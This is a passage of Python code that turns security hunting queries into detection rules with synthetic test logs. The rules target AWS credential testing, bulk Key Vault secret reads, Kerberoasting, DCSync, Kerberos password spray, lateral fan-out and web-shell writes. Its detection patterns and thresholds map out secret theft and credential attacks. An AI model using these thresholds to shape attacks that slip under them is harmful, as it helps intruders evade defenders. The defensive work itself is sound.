GSH, BSH, FSH = "general/sentinel/hunting/", "behaviors/sentinel/hunting/", "frameworks/"
PRIVATE4 = ["10.0.0.0/8", "172.16.0.0/12", "192.168.0.0/16"]  # Kusto ipv4_is_private
PUBLIC_IP4 = r"^\d+\.\d+\.\d+\.\d+$"
SIEM_T0 = 1796119200  # 2026-12-01T10:00:00Z


def siem_time(s):
    """ISO time s seconds (a float) after SIEM_T0."""
    t = datetime.datetime.fromtimestamp(SIEM_T0 + s, datetime.timezone.utc)
    return t.strftime("%Y-%m-%dT%H:%M:%S.%f")[:-3] + "Z"


def ct(s, name, ip="203.0.113.9", arn="arn:aws:iam::111122223333:user/bob", typ="IAMUser", source="ec2.amazonaws.com",
       params=None, error=None, ua="aws-cli/2.15.0", acct="111122223333"):
    """A CloudTrail event (cloud-audit JSONL)."""
    e = {"eventTime": siem_time(s), "eventSource": source, "eventName": name,
         "sourceIPAddress": ip, "userAgent": ua, "recipientAccountId": acct, "awsRegion": "us-east-1",
         "userIdentity": {"type": typ, "arn": arn}, "eventType": "AwsApiCall"}
    if params is not None:
        e["requestParameters"] = params
    if error:
        e["errorCode"] = error
    return {"fmt": "cloud-audit", "file": "cloud.json", "line": e}


def az(s, category, **f):
    """An Azure diagnostic-settings record (cloud-audit JSONL)."""
    return {"fmt": "cloud-audit", "file": "cloud.json", "line": dict({"time": siem_time(s), "category": category}, **f)}


def web(s, ip, uri, status=200, ua="Mozilla/5.0", method="GET"):
    """An Apache/nginx combined access log line."""
    t = datetime.datetime.fromtimestamp(SIEM_T0 + s, datetime.timezone.utc).strftime("%d/%b/%Y:%H:%M:%S +0000")
    return {"fmt": "webaccess", "file": "access.log", "line": f'{ip} - - [{t}] "{method} {uri} HTTP/1.1" {status} 512 "-" "{ua}"'}


def winx(s, eid, data, computer="dc1.corp.local", sysmon=False):
    """A Windows event as XML (sysmon-xml format): Security or Sysmon."""
    prov, chan = ("Microsoft-Windows-Sysmon", "Microsoft-Windows-Sysmon/Operational") if sysmon else ("Microsoft-Windows-Security-Auditing", "Security")
    if sysmon:
        data = dict({"UtcTime": siem_time(s).replace("T", " ")[:-1], "ProcessId": "4242"}, **data)
    d = "".join(f'<Data Name="{k}">{v}</Data>' for k, v in data.items())
    return {"fmt": "sysmon-xml", "file": "events.xml",
            "line": f'<Event><System><Provider Name="{prov}"/><EventID>{eid}</EventID><TimeCreated SystemTime="{siem_time(s)}"/>'
                    f'<EventRecordID>{int(s * 1000) + eid}</EventRecordID><Channel>{chan}</Channel><Computer>{computer}</Computer></System>'
                    f'<EventData>{d}</EventData></Event>'}


def zk(log, s, **f):
    """A Zeek JSON log line."""
    base = {"ts": siem_time(s), "uid": f"C{int(s * 1000)}", "id.orig_h": "10.0.0.9", "id.orig_p": 50000, "id.resp_h": "10.0.0.20", "id.resp_p": 88}
    base.update({k.replace("__", "."): v for k, v in f.items()})
    return {"fmt": "zeek", "file": log + ".log", "line": base}


def ev(s, event_type, **f):
    """A Suricata EVE JSON line."""
    base = {"timestamp": siem_time(s)[:-1] + "000+0000", "event_type": event_type, "src_ip": "10.0.0.9", "src_port": 50000,
            "dest_ip": "203.0.113.20", "dest_port": 80, "proto": "TCP", "flow_id": int(s * 1000) + 1}
    base.update(f)
    return {"fmt": "suricata-eve", "file": "eve.json", "line": base}


def tty(s, data_hex, comm="bash"):
    """An auditd TTY record."""
    return {"fmt": "auditd", "file": "audit.log",
            "line": f"type=TTY msg=audit({SIEM_T0 + s:.3f}:{int(s) + 1}): tty pid=4242 uid=0 auid=1000 ses=3 major=136 minor=0 comm=\"{comm}\" data={data_hex}"}


def osq(s, query, **cols):
    """An osquery result log line (event format)."""
    return {"fmt": "jsonl", "file": "osquery.json",
            "line": {"name": query, "hostIdentifier": "web1", "unixTime": SIEM_T0 + int(s), "epoch": 0, "counter": 1,
                     "numerics": False, "columns": cols, "action": "added"}}


def burst(n, fn, start=0, step=1):
    """n events from fn(i, s), s seconds apart."""
    return [fn(i, start + i * step) for i in range(n)]


def own(rid, title, sev, attack, ls, sels, cond, corr, **kw):
    return dict(id=rid, title=title, sev=sev, attack=attack, ls=ls, sels=sels, cond=cond, corr=corr, **kw)


def not_words(words):
    """RE2 for one or more ASCII letters that are not exactly one of words
    (case-sensitive): the complement of a finite set, built on its trie."""
    def walk(prefix):
        nxt = sorted({w[len(prefix)] for w in words if w.startswith(prefix) and len(w) > len(prefix)})
        alts = []
        if prefix and prefix not in words:
            alts.append("")  # the word may end here
        others = "".join(ch for ch in "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz" if ch not in nxt)
        alts.append(f"[{others}][A-Za-z]*")
        alts += [re.escape(ch) + walk(prefix + ch) for ch in nxt]
        return "(?:" + "|".join(alts) + ")"
    return walk("")


def suri_lines(td, rel):
    """(sid, header, options) for every rule line of an upstream .rules file."""
    for line in (td / rel).read_text(encoding="utf-8").splitlines():
        s = line.strip()
        if s and not s.startswith("#"):
            head, o = suri_options(s)
            yield dict(o).get("sid", ""), head, o


def siem_ports(td):
    """The hand-ported SIEM and correlation units (ledger rows with pr 6c)."""
    ct_ls = {"product": "aws", "service": "cloudtrail"}
    priv = [[c("sourceIPAddress", ["cidr"], *PRIVATE4)]]
    out = []

    # U09: GetCallerIdentity for >= 3 identities from one outside address in 10 minutes.
    def gci(i, s, ip="203.0.113.9"):
        return ct(s, "GetCallerIdentity", ip=ip, source="sts.amazonaws.com", arn=f"arn:aws:iam::11112222333{i}:user/u{i}",
                  acct=f"11112222333{i}")
    out.append(dict(unit="U09", ref=BSH + "08-aws-credentials-used-at-machine-speed.kql:17-30",
                    anchor='EventName == "GetCallerIdentity" and UserIdentityType != "AssumedRole"', rules=[
        own("TD_SIEM_U09", "GetCallerIdentity for three or more identities from one outside address in 10 minutes", "MEDIUM", "T1078.004",
            ct_ls, {"call": [[c("eventName", ["cased"], "GetCallerIdentity"), c("sourceIPAddress", ["re"], PUBLIC_IP4)]],
                    "private": priv, "role": [[c("userIdentity.type", ["cased"], "AssumedRole", "AWSService")]]},
            "call and not private and not role",
            {"type": "value_count", "group_by": ["sourceIPAddress"], "field": "userIdentity.arn", "timespan": "10m", "gte": 3})],
        fixtures=[(["TD_SIEM_U09"], burst(3, gci)),
                  ([], burst(2, gci) + [gci(2, 3, ip="203.0.113.10")]),  # third identity from another address
                  ([], burst(2, gci) + [gci(2, 601)])]))  # third identity outside the window

    # U12: one identity and address run >= 3 different foothold calls in an hour.
    foothold = ["CreateKeyPair", "ImportKeyPair", "AllocateAddress", "AssociateAddress", "RunInstances", "CreateVolume",
                "ModifyVolume", "CreateSecurityGroup", "ModifyInstanceAttribute"]
    out.append(dict(unit="U12", ref=BSH + "09-aws-permission-testing-and-the-foothold-that-follows.kql:20-32",
                    anchor='"CreateVolume", "ModifyVolume", "CreateSecurityGroup", "ModifyInstanceAttribute"', rules=[
        own("TD_SIEM_U12", "One identity created a key pair, address, instance or volume: three foothold calls in an hour", "MEDIUM", "T1578.002",
            ct_ls, {"call": [[c("eventName", ["cased"], *foothold)]], "error": [[c("errorCode", ["re"], ".")]]}, "call and not error",
            {"type": "value_count", "group_by": ["userIdentity.arn", "sourceIPAddress"], "field": "eventName", "timespan": "1h", "gte": 3})],
        fixtures=[(["TD_SIEM_U12"], [ct(0, "CreateKeyPair"), ct(60, "AllocateAddress"), ct(120, "RunInstances")]),
                  ([], [ct(0, "CreateKeyPair"), ct(60, "AllocateAddress"), ct(120, "RunInstances", error="Client.UnauthorizedOperation")]),
                  ([], [ct(0, "CreateKeyPair"), ct(60, "AllocateAddress"), ct(120, "RunInstances", arn="arn:aws:iam::111122223333:user/eve")])]))

    # U22: >= 30 Cognito sign-up and recovery calls from one address in an hour.
    def cog(i, s, ip="203.0.113.9"):
        return ct(s, ["SignUp", "InitiateAuth", "ForgotPassword", "ResendConfirmationCode", "RespondToAuthChallenge"][i % 5], ip=ip,
                  source="cognito-idp.amazonaws.com", typ="Unknown", arn="")
    out.append(dict(unit="U22", ref=GSH + "11-cognito-sign-up-abuse-and-the-discovery-sweep-after-it.kql:7-16",
                    anchor='"ForgotPassword", "ResendConfirmationCode", "RespondToAuthChallenge"', rules=[
        own("TD_SIEM_U22", "Thirty or more Cognito sign-up and recovery calls from one address in an hour", "MEDIUM", "T1136.003",
            ct_ls, {"call": [[c("eventSource", ["cased"], "cognito-idp.amazonaws.com"),
                              c("eventName", ["cased"], "SignUp", "InitiateAuth", "ForgotPassword", "ResendConfirmationCode", "RespondToAuthChallenge")]]},
            "call", {"type": "event_count", "group_by": ["sourceIPAddress"], "timespan": "1h", "gte": 30})],
        fixtures=[(["TD_SIEM_U22"], burst(30, cog, step=60)),
                  ([], burst(29, cog, step=60) + [cog(29, 1800, ip="203.0.113.10")]),
                  ([], burst(29, cog, step=60) + [cog(29, 3700)])]))

    # U23: a Cognito identity denied on >= 8 different actions in an hour.
    cog_arn = "arn:aws:sts::111122223333:assumed-role/Cognito_PoolUnauth_Role/CognitoIdentityCredentials"
    def denied(i, s, arn=cog_arn):
        return ct(s, f"List{['Buckets', 'Users', 'Roles', 'Functions', 'Tables', 'Queues', 'Topics', 'Secrets', 'Keys'][i]}",
                  arn=arn, typ="AssumedRole", error="AccessDenied")
    out.append(dict(unit="U23", ref=GSH + "11-cognito-sign-up-abuse-and-the-discovery-sweep-after-it.kql:18-26",
                    anchor='UserIdentityArn has "CognitoIdentityCredentials"', rules=[
        own("TD_SIEM_U23", "Cognito-issued identity denied on eight or more different actions in an hour", "MEDIUM", "T1580",
            ct_ls, {"denied": [[c("userIdentity.arn", ["contains"], "CognitoIdentityCredentials"),
                                c("errorCode", ["contains"], "AccessDenied", "Unauthorized")]]}, "denied",
            {"type": "value_count", "group_by": ["userIdentity.arn", "sourceIPAddress"], "field": "eventName", "timespan": "1h", "gte": 8})],
        fixtures=[(["TD_SIEM_U23"], burst(8, denied, step=60)),
                  ([], burst(7, denied, step=60) + [denied(7, 480, arn="arn:aws:iam::111122223333:user/bob")])]))

    # U21: one application reads >= 20 secrets across >= 3 vaults in 15 minutes: two
    # counts on one key, joined by a temporal correlation.
    kv_ls = {"product": "azure", "service": "keyvault"}
    kv_sel = {"get": [[c("operationName", ["cased"], "SecretGet"), c("resourceId", ["contains"], "/MICROSOFT.KEYVAULT/")]]}
    def kv(i, s, vaults=3, app="11111111-2222-3333-4444-555555555555"):
        return az(s, "AuditEvent", resourceId=f"/SUBSCRIPTIONS/S/RESOURCEGROUPS/RG/PROVIDERS/MICROSOFT.KEYVAULT/VAULTS/KV{i % vaults}",
                  operationName="SecretGet", resultSignature="OK", callerIpAddress="203.0.113.20", identity={"claim": {"appid": app}},
                  properties={"requestUri": f"https://kv{i % vaults}.vault.azure.net/secrets/s{i}/1"})
    key = ["identity.claim.appid"]
    out.append(dict(unit="U21", ref=GSH + "09-bulk-key-vault-secret-reads.kql:7-14", anchor="where SecretGets >= 20 and Vaults >= 3", rules=[
        own("TD_SIEM_U21_GETS", "One application read 20 or more Key Vault secrets in 15 minutes", "LOW", "T1555.006", kv_ls, kv_sel, "get",
            {"type": "event_count", "group_by": key, "timespan": "15m", "gte": 20}),
        own("TD_SIEM_U21_VAULTS", "One application read secrets from three or more Key Vaults in 15 minutes", "LOW", "T1555.006", kv_ls, kv_sel, "get",
            {"type": "value_count", "group_by": key, "field": "resourceId", "timespan": "15m", "gte": 3}),
        dict(id="TD_SIEM_U21", title="Bulk Key Vault secret reads: 20 or more secrets across three or more vaults in 15 minutes by one application",
             sev="MEDIUM", attack="T1555.006",
             corr={"type": "temporal", "rules": ["TD_SIEM_U21_GETS", "TD_SIEM_U21_VAULTS"], "group_by": key, "timespan": "15m"})],
        fixtures=[(["TD_SIEM_U21", "TD_SIEM_U21_GETS", "TD_SIEM_U21_VAULTS"], burst(20, kv, step=10)),
                  (["TD_SIEM_U21_GETS"], burst(20, lambda i, s: kv(i, s, vaults=2), step=10)),
                  (["TD_SIEM_U21_VAULTS"], burst(19, kv, step=10))]))

    # U20: an application assigns a role to itself (initiator id among the targets).
    out.append(dict(unit="U20", ref="general/sentinel/analytics/service-principal-self-role-assignment.yaml:22-30",
                    anchor="| where TargetId == InitiatorId", rules=[
        own("TD_SIEM_U20", "Service principal assigned a role to itself", "HIGH", "T1098.003",
            {"product": "azure", "service": "auditlogs"},
            {"op": [[c("category", ["cased"], "AuditLogs"),
                     c("operationName", ["cased"], "Add member to role", "Add app role assignment to service principal", "Add app role assignment grant to user")]],
             "self": [[c("properties.initiatedBy.app.servicePrincipalId", ["re"], "."),
                       c("properties.initiatedBy.app.servicePrincipalId", ["fieldref"], "properties.targetResources.id")]]},
            "op and self", None)],
        fixtures=[(["TD_SIEM_U20"], [az(0, "AuditLogs", operationName="Add member to role", properties={
                      "initiatedBy": {"app": {"servicePrincipalId": "sp-9", "displayName": "Evil"}},
                      "targetResources": [{"id": "role-1", "displayName": "Global Administrator"}, {"id": "sp-9", "displayName": "Evil"}]})]),
                  ([], [az(0, "AuditLogs", operationName="Add member to role", properties={
                      "initiatedBy": {"app": {"servicePrincipalId": "sp-9", "displayName": "Evil"}},
                      "targetResources": [{"id": "role-1", "displayName": "Global Administrator"}, {"id": "sp-7", "displayName": "Other"}]})])]))

    # U39: bracketed-paste codes in TTY input.
    out.append(dict(unit="U39", ref=FSH + "artex/sentinel/hunting/30-bracketed-paste-bytes-in-shell-input.kql:15-20",
                    anchor='SyslogMessage contains "1b5b3230307e"', rules=[
        own("TD_SIEM_U39", "Bracketed-paste codes in shell input (ESC[200~), an agent driving a raw shell", "LOW", "T1059.004",
            {"product": "linux", "service": "auditd"},
            {"paste": [[c("data", ["contains"], "[200~", "[201~")], [c("TTY.data", ["contains"], "1b5b3230307e")],
                       [c("USER_TTY.data", ["contains"], "1b5b3230307e")]]}, "paste", None)],
        fixtures=[(["TD_SIEM_U39"], [tty(0, "1B5B3230307E69640D")]), ([], [tty(0, "69640D")])]))

    # U26: Kerberoasting (RC4 tickets for >= 10 services), DCSync rights used by a
    # non-DC account, and WinRM to >= 10 machines in 10 minutes.
    sec = {"product": "windows", "service": "security"}
    def tgs(i, s, enc="0x17", user="bob@CORP.LOCAL"):
        return winx(s, 4769, {"TargetUserName": user, "ServiceName": f"svc{i:02d}", "TicketEncryptionType": enc,
                              "IpAddress": "::ffff:10.0.0.9", "Status": "0x0"})
    def winrm(i, s, port="5985"):
        return winx(s, 3, {"Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "Protocol": "tcp", "Initiated": "true",
                           "SourceIp": "10.0.0.9", "DestinationIp": f"10.0.1.{i + 1}", "DestinationPort": port}, computer="ws1", sysmon=True)
    out.append(dict(unit="U26", ref=GSH + "15-kerberoasting-dcsync-and-winrm-fan-out.kql:9-38",
                    anchor='"89e95b76-444d-4c62-991a-0facbeda640c"', rules=[
        own("TD_SIEM_U26_RC4", "One account asked for RC4 service tickets for ten or more services in 10 minutes (Kerberoasting)", "HIGH", "T1558.003",
            sec, {"tgs": [[c("EventID", ["num"], "4769"), c("TicketEncryptionType", [], "0x17")]],
                  "machine": [[c("ServiceName", ["endswith"], "$")], [c("TargetUserName", ["contains"], "$@")]]}, "tgs and not machine",
            {"type": "value_count", "group_by": ["TargetUserName", "IpAddress"], "field": "ServiceName", "timespan": "10m", "gte": 10}),
        own("TD_SIEM_U26_DCSYNC", "Directory replication rights used by an account that is not a domain controller (DCSync)", "HIGH", "T1003.006",
            sec, {"repl": [[c("EventID", ["num"], "4662"), c("Properties", ["contains"], "1131f6aa-9c07-11d1-f79f-00c04fc2dcd2",
                                                                "1131f6ad-9c07-11d1-f79f-00c04fc2dcd2", "89e95b76-444d-4c62-991a-0facbeda640c")]],
                  "dc": [[c("SubjectUserName", ["endswith"], "$")], [c("SubjectUserName", ["startswith"], "MSOL_")]]}, "repl and not dc", None),
        own("TD_SIEM_U26_WINRM", "One host opened WinRM to ten or more machines in 10 minutes", "MEDIUM", "T1021.006",
            {"product": "windows", "category": "network_connection"},
            {"winrm": [[c("DestinationPort", ["num"], "5985", "5986"), c("Initiated", [], "true")]]}, "winrm",
            {"type": "value_count", "group_by": ["Computer"], "field": "DestinationIp", "timespan": "10m", "gte": 10})],
        fixtures=[(["TD_SIEM_U26_RC4"], burst(10, tgs, step=5)),
                  ([], burst(9, tgs, step=5) + [tgs(9, 50, enc="0x12")]),
                  (["TD_SIEM_U26_DCSYNC"], [winx(0, 4662, {"SubjectUserName": "bob", "ObjectName": "DC=corp,DC=local",
                                                            "Properties": "%%7688 {1131f6aa-9c07-11d1-f79f-00c04fc2dcd2}"})]),
                  ([], [winx(0, 4662, {"SubjectUserName": "DC1$", "ObjectName": "DC=corp,DC=local",
                                       "Properties": "%%7688 {1131f6aa-9c07-11d1-f79f-00c04fc2dcd2}"})]),
                  ([], [winx(0, 4662, {"SubjectUserName": "MSOL_0a1b2c3d4e5f", "ObjectName": "DC=corp,DC=local",
                                       "Properties": "%%7688 {1131f6aa-9c07-11d1-f79f-00c04fc2dcd2}"})]),
                  ([], burst(10, tgs, step=70)),  # ten services over 10.5 minutes
                  ([], burst(10, winrm, step=70)),
                  (["TD_SIEM_U26_WINRM"], burst(10, winrm, step=5)),
                  ([], burst(9, winrm, step=5) + [winrm(9, 50, port="445")])]))

    # U16: Kerberos user enumeration or spray from one address (>= 25 accounts and
    # >= 10 unknown-name or bad-password failures in 10 minutes), and network
    # logons from one address to >= 10 hosts. Grouped by the address without
    # ::ffff: (IpAddressPlain, as upstream's trim_start); the counts read
    # referenced rules, which report only through the correlations.
    krb = ["IpAddressPlain"]
    def asreq(i, s, eid=4768, status="0x6", ip="::ffff:10.0.0.9"):
        return winx(s, eid, {"TargetUserName": f"user{i:02d}", "ServiceName": "krbtgt", "IpAddress": ip, "Status": status})
    def netlogon(i, s, pkg="NTLM"):
        return winx(s, 4624, {"TargetUserName": "bob", "LogonType": "3", "AuthenticationPackageName": pkg, "IpAddress": "10.0.0.9"},
                    computer=f"srv{i:02d}.corp.local")
    step = "One step of the U16 correlations; it reports only through them."
    out.append(dict(unit="U16", ref=GSH + "03-kerbrute-enumeration-and-netexec-fan-out.kql:13-29",
                    anchor="where Accounts >= 25 and (Unknown >= 10 or BadPassword >= 10)", rules=[
        own("TD_SIEM_U16_KRB", "Kerberos TGT request or pre-authentication failure (4768, 4771)", "INFO", "T1087.002", sec,
            {"krb": [[c("EventID", ["num"], "4768", "4771")]]}, "krb", None, desc=step),
        own("TD_SIEM_U16_UNKNOWN_EVENT", "Kerberos TGT request for an unknown account (4768 0x6)", "INFO", "T1087.002", sec,
            {"unknown": [[c("EventID", ["num"], "4768"), c("Status", [], "0x6")]]}, "unknown", None, desc=step),
        own("TD_SIEM_U16_BADPW_EVENT", "Kerberos pre-authentication failure (4771 0x18)", "INFO", "T1110.003", sec,
            {"badpw": [[c("EventID", ["num"], "4771"), c("Status", [], "0x18")]]}, "badpw", None, desc=step),
        dict(id="TD_SIEM_U16_ACCOUNTS", title="One address asked the KDC about 25 or more accounts in 10 minutes", sev="LOW", attack="T1087.002",
             corr={"type": "value_count", "rules": ["TD_SIEM_U16_KRB"], "group_by": krb, "field": "TargetUserName", "timespan": "10m", "gte": 25}),
        dict(id="TD_SIEM_U16_UNKNOWN", title="Ten or more Kerberos requests for unknown accounts from one address in 10 minutes", sev="LOW", attack="T1087.002",
             corr={"type": "event_count", "rules": ["TD_SIEM_U16_UNKNOWN_EVENT"], "group_by": krb, "timespan": "10m", "gte": 10}),
        dict(id="TD_SIEM_U16_BADPW", title="Ten or more Kerberos pre-authentication failures from one address in 10 minutes", sev="LOW", attack="T1110.003",
             corr={"type": "event_count", "rules": ["TD_SIEM_U16_BADPW_EVENT"], "group_by": krb, "timespan": "10m", "gte": 10}),
        dict(id="TD_SIEM_U16", title="Kerberos user enumeration: 25 or more accounts and 10 or more unknown-name failures from one address in 10 minutes",
             sev="HIGH", attack="T1087.002", corr={"type": "temporal", "rules": ["TD_SIEM_U16_ACCOUNTS", "TD_SIEM_U16_UNKNOWN"], "group_by": krb, "timespan": "10m"}),
        dict(id="TD_SIEM_U16_SPRAY", title="Kerberos password spray: 25 or more accounts and 10 or more bad-password failures from one address in 10 minutes",
             sev="HIGH", attack="T1110.003", corr={"type": "temporal", "rules": ["TD_SIEM_U16_ACCOUNTS", "TD_SIEM_U16_BADPW"], "group_by": krb, "timespan": "10m"}),
        own("TD_SIEM_U16_NETLOGON", "Network logons (type 3, NTLM or Kerberos) from one address to ten or more hosts in 10 minutes", "MEDIUM", "T1021.002", sec,
            {"logon": [[c("EventID", ["num"], "4624"), c("LogonType", ["num"], "3"), c("AuthenticationPackageName", ["cased"], "NTLM", "Kerberos")]]}, "logon",
            {"type": "value_count", "group_by": ["IpAddress"], "field": "Computer", "timespan": "10m", "gte": 10})],
        fixtures=[(["TD_SIEM_U16", "TD_SIEM_U16_ACCOUNTS", "TD_SIEM_U16_UNKNOWN", "TD_SIEM_U16_KRB", "TD_SIEM_U16_UNKNOWN_EVENT"], burst(25, asreq, step=2)),
                  (["TD_SIEM_U16_SPRAY", "TD_SIEM_U16_ACCOUNTS", "TD_SIEM_U16_BADPW", "TD_SIEM_U16_KRB", "TD_SIEM_U16_BADPW_EVENT"],
                   burst(25, lambda i, s: asreq(i, s, eid=4771, status="0x18"), step=2)),
                  # the same address logged with and without ::ffff: is one key
                  (["TD_SIEM_U16", "TD_SIEM_U16_ACCOUNTS", "TD_SIEM_U16_UNKNOWN", "TD_SIEM_U16_KRB", "TD_SIEM_U16_UNKNOWN_EVENT"],
                   burst(25, lambda i, s: asreq(i, s, ip="10.0.0.9" if i % 2 else "::ffff:10.0.0.9"), step=2)),
                  (["TD_SIEM_U16_UNKNOWN", "TD_SIEM_U16_KRB", "TD_SIEM_U16_UNKNOWN_EVENT"], burst(24, asreq, step=2)),  # 24 accounts
                  (["TD_SIEM_U16_ACCOUNTS", "TD_SIEM_U16_KRB", "TD_SIEM_U16_UNKNOWN_EVENT"],
                   burst(25, lambda i, s: asreq(i, s, status="0x6" if i < 9 else "0x0"), step=2)),
                  (["TD_SIEM_U16_UNKNOWN", "TD_SIEM_U16_KRB", "TD_SIEM_U16_UNKNOWN_EVENT"], burst(25, asreq, step=30)),  # 25 accounts over 12 minutes
                  ([], [winx(0, 4769, {"TargetUserName": "bob", "ServiceName": "svc", "IpAddress": "::ffff:10.0.0.9", "Status": "0x0"})]),
                  (["TD_SIEM_U16_NETLOGON"], burst(10, netlogon, step=5)),
                  ([], burst(9, netlogon, step=5) + [netlogon(9, 50, pkg="Negotiate")]),
                  ([], burst(10, netlogon, step=70))]))  # ten hosts over 10.5 minutes

    # ZEEK-B-KRB-ENUM: one source asks the KDC about >= 25 accounts and gets >= 10
    # unknown-name or pre-authentication failures in 10 minutes (kerberos.log).
    # Accounts come from AS requests and from code 6/24 errors on any request
    # (krb_as_request and krb_error, 76-90).
    zeek_ls = {"product": "zeek", "category": "network"}
    orig = ["id.orig_h"]
    def zas(i, s, err="KDC_ERR_C_PRINCIPAL_UNKNOWN", src="10.0.0.9", rt="AS"):
        f = {"request_type": rt, "client": f"user{i:02d}/CORP.LOCAL", "service": "krbtgt/CORP.LOCAL", "success": err == ""}
        if err:
            f["error_msg"] = err
        return zk("kerberos", s, id__orig_h=src, **f)
    fail = [c("error_msg", ["cased"], "KDC_ERR_C_PRINCIPAL_UNKNOWN", "KDC_ERR_PREAUTH_FAILED")]
    zstep = "One step of TD_ZEEK_B_KRB_ENUM; it reports only through it."
    out.append(dict(unit="ZEEK-B-KRB-ENUM", ref=ZB + "kerberos-enum-and-fan-out.zeek:23-24,36-59,76-90", anchor="const krb_min_accounts: count = 25", rules=[
        own("TD_ZEEK_B_KRB_ENUM_NAME", "Kerberos AS request, or an unknown-name or pre-authentication error (Zeek kerberos.log)", "INFO", "T1087.002", zeek_ls,
            {"as": [[c("request_type", ["cased"], "AS")], fail]}, "as", None, desc=zstep),
        own("TD_ZEEK_B_KRB_ENUM_FAIL", "Kerberos unknown-name or pre-authentication error (Zeek kerberos.log)", "INFO", "T1110.003", zeek_ls,
            {"fail": [fail]}, "fail", None, desc=zstep),
        dict(id="TD_ZEEK_B_KRB_ENUM_ACCOUNTS", title="One source asked the KDC about 25 or more accounts in 10 minutes (Zeek kerberos.log)", sev="LOW", attack="T1087.002",
             corr={"type": "value_count", "rules": ["TD_ZEEK_B_KRB_ENUM_NAME"], "group_by": orig, "field": "client", "timespan": "10m", "gte": 25}),
        dict(id="TD_ZEEK_B_KRB_ENUM_FAILURES", title="Ten or more Kerberos unknown-name or pre-authentication failures from one source in 10 minutes (Zeek kerberos.log)",
             sev="LOW", attack="T1110.003",
             corr={"type": "event_count", "rules": ["TD_ZEEK_B_KRB_ENUM_FAIL"], "group_by": orig, "timespan": "10m", "gte": 10}),
        dict(id="TD_ZEEK_B_KRB_ENUM", title="Kerberos enumeration or spray from one source: 25 or more accounts and 10 or more failures in 10 minutes",
             sev="HIGH", attack="T1087.002", desc="Zeek counts client names lowercased; this port counts them as logged (a superset when one name appears in two casings).",
             corr={"type": "temporal", "rules": ["TD_ZEEK_B_KRB_ENUM_ACCOUNTS", "TD_ZEEK_B_KRB_ENUM_FAILURES"], "group_by": orig, "timespan": "10m"})],
        fixtures=[(["TD_ZEEK_B_KRB_ENUM", "TD_ZEEK_B_KRB_ENUM_ACCOUNTS", "TD_ZEEK_B_KRB_ENUM_FAILURES", "TD_ZEEK_B_KRB_ENUM_NAME", "TD_ZEEK_B_KRB_ENUM_FAIL"],
                   burst(25, zas, step=2)),
                  # failed TGS requests name accounts too
                  (["TD_ZEEK_B_KRB_ENUM", "TD_ZEEK_B_KRB_ENUM_ACCOUNTS", "TD_ZEEK_B_KRB_ENUM_FAILURES", "TD_ZEEK_B_KRB_ENUM_NAME", "TD_ZEEK_B_KRB_ENUM_FAIL"],
                   burst(25, lambda i, s: zas(i, s, err="KDC_ERR_PREAUTH_FAILED", rt="TGS"), step=2)),
                  (["TD_ZEEK_B_KRB_ENUM_ACCOUNTS", "TD_ZEEK_B_KRB_ENUM_NAME", "TD_ZEEK_B_KRB_ENUM_FAIL"],
                   burst(25, lambda i, s: zas(i, s, err="KDC_ERR_C_PRINCIPAL_UNKNOWN" if i < 9 else ""), step=2)),
                  (["TD_ZEEK_B_KRB_ENUM_FAILURES", "TD_ZEEK_B_KRB_ENUM_NAME", "TD_ZEEK_B_KRB_ENUM_FAIL"], burst(24, zas, step=2)),
                  (["TD_ZEEK_B_KRB_ENUM_FAILURES", "TD_ZEEK_B_KRB_ENUM_NAME", "TD_ZEEK_B_KRB_ENUM_FAIL"], burst(25, zas, step=30)),  # 25 accounts over 12 minutes
                  ([], [zas(0, 0, err="", rt="TGS")])]))

    # ZEEK-B-FANOUT: one source speaks SMB or WinRM (data both ways) to >= 10 hosts in 10 minutes.
    def smb(i, s, hist="ShADadFf", port=445):
        return zk("conn", s, id__resp_h=f"10.0.1.{i + 1}", id__resp_p=port, proto="tcp", conn_state="SF", history=hist)
    out.append(dict(unit="ZEEK-B-FANOUT", ref=ZB + "kerberos-enum-and-fan-out.zeek:25-27,61-73,92-98", anchor='"D" in c$history && "d" in c$history', rules=[
        own("TD_ZEEK_B_FANOUT", "One source spoke SMB or WinRM to ten or more hosts in 10 minutes", "MEDIUM", "T1021.002", zeek_ls,
            {"conn": [[c("id.resp_p", ["num"], "445", "5985", "5986"), c("proto", ["cased"], "tcp"),
                       c("history", ["contains", "cased"], "D"), c("history", ["contains", "cased"], "d")]]}, "conn",
            {"type": "value_count", "group_by": orig, "field": "id.resp_h", "timespan": "10m", "gte": 10})],
        fixtures=[(["TD_ZEEK_B_FANOUT"], burst(10, smb, step=5)),
                  ([], burst(9, smb, step=5) + [smb(9, 50, hist="ShAFf")])]))  # handshake only: no data both ways

    # U24: server-side scripts written into web folders by something other than a
    # deployment tool (KQL 13), and Cairn's uploader-shell shapes (cairn 05).
    deployers = r"(?i)(?:^|[\\/])(?:msdeploy\.exe|git\.exe|git|rsync|dpkg|rpm|apt|yum|dotnet\.exe|octopus\.tentacle\.exe)$"
    webprocs = r"(?:^|[\\/])(?:php-fpm|php|php-cgi|php-cgi\.exe|httpd|apache2|nginx|w3wp\.exe|java|java\.exe|tomcat9|node|node\.exe|python3|mysqld|sqlservr\.exe)$"
    fe = {"category": "file_event"}
    def fwrite(s, path, image, op=11):
        return winx(s, op, {"Image": image, "TargetFilename": path}, computer="web1", sysmon=True)
    out.append(dict(unit="U24", ref=GSH + "13-scripts-written-into-web-directories.kql:9-20", anchor='"dotnet.exe", "octopus.tentacle.exe"',
                    rules=[
        own("TD_SIEM_U24", "Server-side script written into a web folder by a process that is not a deployment tool", "MEDIUM", "T1505.003", fe,
            {"script": [[c("TargetFilename", ["endswith"], ".jsp", ".jspx", ".php", ".phtml", ".asp", ".aspx", ".ashx", ".asmx"),
                         c("TargetFilename", ["contains"], "\\inetpub\\", "\\webapps\\", "\\htdocs\\", "/var/www/", "/webapps/", "/usr/share/nginx/")]],
             "deployer": [[c("Image", ["re"], deployers)]], "deleted": [[c("FileOp", [], "delete")]]},
            "script and not deployer and not deleted", None),
        own("TD_SIEM_U24_WEBPROC", "Web or database process wrote a script with an innocuous name, or any script, into a web root (Cairn uploader shell)",
            "MEDIUM", "T1505.003", fe,
            {"proc": [[c("Image", ["re"], "(?i)" + webprocs)]],
             "root": [[c("TargetFilename", ["contains"], "/var/www/", "/usr/share/nginx/", "/srv/", "/home/", "/opt/", "\\inetpub\\", "\\htdocs\\",
                         "/webapps/", "/htdocs/", "/public_html/")]],
